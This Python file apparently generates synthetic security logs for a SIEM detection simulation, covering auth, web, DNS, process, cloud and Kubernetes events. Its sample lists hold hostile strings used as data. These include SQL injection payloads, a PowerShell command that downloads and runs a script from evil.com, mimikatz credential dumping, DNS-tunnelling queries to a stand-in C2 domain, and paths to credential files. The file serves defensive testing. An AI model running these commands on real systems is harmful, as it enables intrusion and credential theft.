"""
PT Smart Asia Energy - SIEM Blind Spot Simulation
Log Sources Generator: Simulates realistic log events from all monitored sources
"""
import uuid as _uuid
import random
import json
from datetime import datetime
from typing import Dict, List, Optional

# Source categories for log generation
AUTH_EVENTS = ["ssh_login", "rdp_login", "ad_login", "vpn_login", "api_auth", "console_login"]
WEB_PAYLOADS = [
    "GET /index.html HTTP/1.1",
    "POST /api/users HTTP/1.1 {\"name\":\"John\"}",
    "GET /search?q=test' OR 1=1-- HTTP/1.1",
    "GET /api/data?id=1 UNION SELECT * FROM users-- HTTP/1.1",
    "POST /login?user=admin&pass=1;DROP TABLE users HTTP/1.1",
    "GET /static/style.css HTTP/1.1",
    "POST /api/upload HTTP/1.1 {\"file\":\"malware.exe\"}",
    "GET /admin/config HTTP/1.1",
]
DNS_QUESTIONS = [
    ("www.google.com", False),
    ("api.empresa.com", False),
    ("mail.company.com", False),
    ("aHR0cHM6Ly9tYWxpY2lvdXMuZXZpbA.data.evil-c2.com", True),
    ("ZXhmaWx0cmF0ZWQtZGF0YS1oZXJl.data.evil-c2.com", True),
    ("dGVzdC1kb21haW4uY29t.data.evil-c2.com", True),
    ("update.company.com", False),
    ("dns.company.com", False),
]
SUSPICIOUS_PROCESSES = [
    ("powershell.exe", "IEX(New-Object Net.WebClient).DownloadString('http://evil.com/m.ps1')"),
    ("cmd.exe", "/c whoami /all"),
    ("psexec.exe", "\\\\fileserver\\admin$\\cmd.exe"),
    ("mimikatz.exe", "sekurlsa::logonpasswords"),
    ("wsmprovhost.exe", "WinRM lateral movement"),
    ("certutil.exe", "-decode payload.b64 malware.exe"),
    ("svchost.exe", "legitimate system process"),
]
SENSITIVE_FILES = [
    "/etc/passwd", "/etc/shadow", "C:\\Windows\\System32\\config\\SAM",
    "/opt/app/database/users.db", "C:\\Data\\financial_report.xlsx",
    "/home/admin/.ssh/id_rsa", "C:\\Data\\employee_records.csv",
]
CLOUD_ACTIONS = [
    ("aws", "ec2:DescribeInstances", "us-east-1", False, False),
    ("aws", "iam:CreateUser", "us-east-1", True, True),
    ("aws", "s3:GetObject", "us-west-2", False, False),
    ("gcp", "storage.objects.list", "us-central1", False, False),
    ("azure", "management:ListSubscriptions", "eastus", False, False),
    ("aws", "iam:PutUserPolicy", "us-east-1", True, True),
    ("aws", "ec2:RunInstances", "cn-north-1", True, True),
    ("aws", "organizations:CreateOrganizationalUnit", "eu-west-1", True, True),
]
K8S_ACTIONS = [
    ("default", ["get", "list"], "safe"),
    ("kube-system", ["delete", "clusterrole_binding"], "risky"),
    ("default", ["create", "service_account_token"], "risky"),
    ("production", ["exec", "pod"], "risky"),
    ("default", ["get", "list", "watch"], "safe"),
    ("kube-system", ["delete", "daemonset"], "risky"),
]
NETWORK_EVENTS = [
    ("192.168.1.100", "10.0.0.1", 443, "HTTPS", "allow"),
    ("10.0.0.50", "172.16.0.1", 22, "SSH", "allow"),
    ("192.168.1.1", "10.0.0.0", 0, "SCAN", "block"),
    ("10.0.0.100", "8.8.8.8", 53, "DNS", "allow"),
]
ATTACKER_IPS = [
    "203.0.113.42", "198.51.100.77", "192.0.2.15",
    "185.220.101.33", "91.219.237.99", "45.33.32.156",
    "78.128.113.34", "104.244.76.13",
]
NORMAL_IPS = [
    "192.168.1.10", "192.168.1.20", "10.0.0.5", "10.0.0.15",
    "172.16.0.10", "172.16.0.20",
]


def generate_auth_event() -> Dict:
    """Generate a realistic authentication event"""
    is_attack = random.random() < 0.15
    source_ip = random.choice(ATTACKER_IPS) if is_attack else random.choice(NORMAL_IPS)
    user = random.choice(["admin", "root", "svc_backup", "jsmith", "dbadmin", "iis_admin", "www-data"])

    return {
        "event_type": "auth",
        "timestamp": datetime.utcnow().isoformat(),
        "service": random.choice(["ssh", "rdp", "ad", "vpn", "api"]),
        "protocol": random.choice(["ssh", "kerberos", "ntlm", "oauth2"]),
        "source_ip": source_ip,
        "user": user,
        "status": "failure" if is_attack else random.choice(["success", "success", "success", "failure"]),
        "method": random.choice(["password", "key", "token", "certificate"]),
        "hostname": f"server-{random.randint(1,50):02d}.internal",
        "severity": "high" if is_attack and random.random() < 0.5 else "info",
        "message": f"Authentication {'failed' if is_attack else 'succeeded'} for {user}"
    }


def generate_web_event() -> Dict:
    """Generate a web application event"""
    is_attack = random.random() < 0.12
    source_ip = random.choice(ATTACKER_IPS) if is_attack else random.choice(NORMAL_IPS)

    if is_attack:
        payload = random.choice(WEB_PAYLOADS[2:5])  # Attack payloads
        status = random.choice([400, 403, 500])
    else:
        payload = random.choice(WEB_PAYLOADS[0:2] + WEB_PAYLOADS[6:])
        status = random.choice([200, 200, 200, 201, 301, 304])

    return {
        "event_type": "web",
        "timestamp": datetime.utcnow().isoformat(),
        "source_ip": source_ip,
        "uri": payload.split()[1] if "HTTP" in payload else "/",
        "request_body": payload if "HTTP" in payload else "",
        "method": "POST" if "POST" in payload else "GET",
        "status_code": status,
        "user_agent": random.choice([
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "python-requests/2.28.0",
            "curl/7.68.0",
            "sqlmap/1.6",
            "Nikto/2.1.6",
        ]),
        "severity": "high" if is_attack else "info"
    }


def generate_dns_event() -> Dict:
    """Generate a DNS query event"""
    query, is_suspicious = random.choice(DNS_QUESTIONS)
    return {
        "event_type": "dns_raw",
        "timestamp": datetime.utcnow().isoformat(),
        "source_ip": random.choice(NORMAL_IPS),
        "query": query,
        "query_type": random.choice(["A", "AAAA", "TXT", "MX", "CNAME"]),
        "response": f"{'1.2.3.4' if not is_suspicious else '5.6.7.8'}",
        "query_length": len(query),
        "query_count": random.randint(50, 200) if is_suspicious else 1,
        "severity": "high" if is_suspicious else "info"
    }


def generate_process_event() -> Dict:
    """Generate a process creation event"""
    is_suspicious = random.random() < 0.10
    proc = random.choice(SUSPICIOUS_PROCESSES if is_suspicious else SUSPICIOUS_PROCESSES[-1:])

    return {
        "event_type": "process",
        "timestamp": datetime.utcnow().isoformat(),
        "hostname": f"host-{random.randint(1,100):03d}.internal",
        "process_name": proc[0],
        "pid": random.randint(1000, 65000),
        "command_line": proc[1],
        "parent_process": random.choice(["explorer.exe", "svchost.exe", "powershell.exe", "cmd.exe"]),
        "severity": "critical" if any(p in proc[0].lower() for p in ["psexec", "mimikatz", "wsmprovhost"]) else "medium",
        "message": f"Process {proc[0]} started"
    }


def generate_file_event(attack_scenario: str = "normal") -> Dict:
    """Generate a file operation event"""
    is_ransomware = attack_scenario == "ransomware"
    if is_ransomware:
        return {
            "event_type": "file",
            "timestamp": datetime.utcnow().isoformat(),
            "hostname": f"fileserver-{random.randint(1,5):02d}.internal",
            "file_path": random.choice(SENSITIVE_FILES),
            "action": random.choice(["encrypt", "rename", "delete_shadow_copy"]),
            "user": "SYSTEM" if random.random() < 0.5 else random.choice(["admin", "SYSTEM"]),
            "patterns": ["mass_file_rename", "ransom_note", "shadow_copy_delete"],
            "operation_count": random.randint(100, 5000),
            "severity": "critical",
            "message": "Massive file operations detected - possible ransomware"
        }
    return {
        "event_type": "file",
        "timestamp": datetime.utcnow().isoformat(),
        "hostname": f"host-{random.randint(1,50):03d}.internal",
        "file_path": random.choice(["C:\\Windows\\System32\\drivers\\etc\\hosts",
                                     "/var/log/auth.log", "/tmp/session.dat"]),
        "action": random.choice(["read", "write", "modify", "create"]),
        "user": random.choice(["admin", "user1", "www-data", "system"]),
        "severity": "low",
        "message": "Normal file operation"
    }


def generate_network_event(is_scan: bool = False) -> Dict:
    """Generate a network connection event"""
    if is_scan:
        return {
            "event_type": "network",
            "timestamp": datetime.utcnow().isoformat(),
            "source_ip": random.choice(ATTACKER_IPS),
            "dest_ip": f"10.0.{random.randint(0,255)}.{random.randint(1,254)}",
            "port": 0,
            "protocol": "TCP",
            "action": "scan",
            "scan_ports": random.randint(100, 65535),
            "unique_destinations": random.randint(20, 500),
            "beacon_interval_variance": None,
            "severity": "medium"
        }

    # Beaconing behavior (C2)
    if random.random() < 0.08:
        return {
            "event_type": "network",
            "timestamp": datetime.utcnow().isoformat(),
            "source_ip": random.choice(NORMAL_IPS),
            "dest_ip": random.choice(ATTACKER_IPS),
            "port": random.choice([443, 8443, 4444, 8080]),
            "protocol": "HTTPS",
            "action": "connect",
            "scan_ports": 0,
            "unique_destinations": 0,
            "beacon_interval_variance": random.uniform(0.01, 0.15),
            "severity": "high"
        }

    src, dst, port, proto, action = random.choice(NETWORK_EVENTS)
    return {
        "event_type": "network",
        "timestamp": datetime.utcnow().isoformat(),
        "source_ip": src,
        "dest_ip": dst,
        "port": port,
        "protocol": proto,
        "action": action,
        "scan_ports": 0,
        "unique_destinations": 0,
        "beacon_interval_variance": None,
        "severity": "info"
    }


def generate_cloud_event() -> Dict:
    """Generate a cloud API event"""
    is_anomalous = random.random() < 0.12
    if is_anomalous:
        cloud, action, region, privileged, anomalous = random.choice(CLOUD_ACTIONS[3:])
    else:
        cloud, action, region, privileged, anomalous = random.choice(CLOUD_ACTIONS[:3])

    return {
        "event_type": "cloud",
        "timestamp": datetime.utcnow().isoformat(),
        "provider": cloud,
        "region": region,
        "api_call": action,
        "user": random.choice(["admin", "svc_account", "root_user", "developer1"]),
        "resource": random.choice(["ec2", "s3", "iam", "rds", "lambda", "cloudformation"]),
        "source_ip": random.choice(ATTACKER_IPS if anomalous else NORMAL_IPS),
        "privileged_action": privileged or anomalous,
        "anomalous_region": anomalous,
        "severity": "high" if anomalous or privileged else "info"
    }


def generate_k8s_event() -> Dict:
    """Generate a Kubernetes event"""
    is_risky = random.random() < 0.10
    if is_risky:
        ns, actions, _ = random.choice(K8S_ACTIONS[1:4])
    else:
        ns, actions, _ = random.choice(K8S_ACTIONS[4:])

    return {
        "event_type": "kubernetes",
        "timestamp": datetime.utcnow().isoformat(),
        "pod": f"app-{random.randint(1,100)}-{_uuid.uuid4().hex[:8]}",
        "namespace": ns,
        "container": f"app-container-{random.randint(1,5)}",
        "actions": actions,
        "node": f"node-{random.randint(1,10)}",
        "severity": "critical" if is_risky else "low"
    }


def generate_endpoint_event() -> Dict:
    """Generate an endpoint security event"""
    return {
        "event_type": "endpoint",
        "timestamp": datetime.utcnow().isoformat(),
        "hostname": f"endpoint-{random.randint(1,200):03d}.internal",
        "process_name": random.choice(SUSPICIOUS_PROCESSES)[0],
        "pid": random.randint(100, 65000),
        "command_line": random.choice(SUSPICIOUS_PROCESSES)[1],
        "parent_process": random.choice(["explorer.exe", "services.exe", "svchost.exe"]),
        "severity": random.choice(["info", "info", "medium", "high"])
    }


def generate_log_event(source_id: str) -> Dict:
    """Generate a log event appropriate for the given source"""
    generator_map = {
        "cloud_gcp": generate_cloud_event,
        "cloud_aws": generate_cloud_event,
        "cloud_azure": generate_cloud_event,
        "onprem_servers": lambda: random.choice([generate_auth_event, generate_process_event, generate_file_event, generate_system_event])(),
        "kubernetes": generate_k8s_event,
        "network_firewall": lambda: random.choice([generate_network_event, generate_dns_event])(),
        "endpoint_security": generate_endpoint_event,
        "applications": generate_web_event,
    }

    generator = generator_map.get(source_id, generate_auth_event)
    return generator()


def generate_system_event() -> Dict:
    """Generate a generic system event"""
    return {
        "event_type": "system",
        "timestamp": datetime.utcnow().isoformat(),
        "hostname": f"server-{random.randint(1,50):02d}.internal",
        "user": random.choice(["admin", "system", "root", "www-data"]),
        "process": random.choice(["sshd", "nginx", "systemd", "cron", "kernel"]),
        "severity": random.choice(["info", "info", "warning"]),
        "message": random.choice([
            "Service started successfully",
            "Configuration reload completed",
            "Certificate expires in 30 days",
            "Disk usage at 75%",
            "Failed to connect to database",
            "Backup completed successfully",
            "User session expired",
            "Firewall rule updated",
            "DNS resolution timeout",
            "Memory usage elevated"
        ])
    }
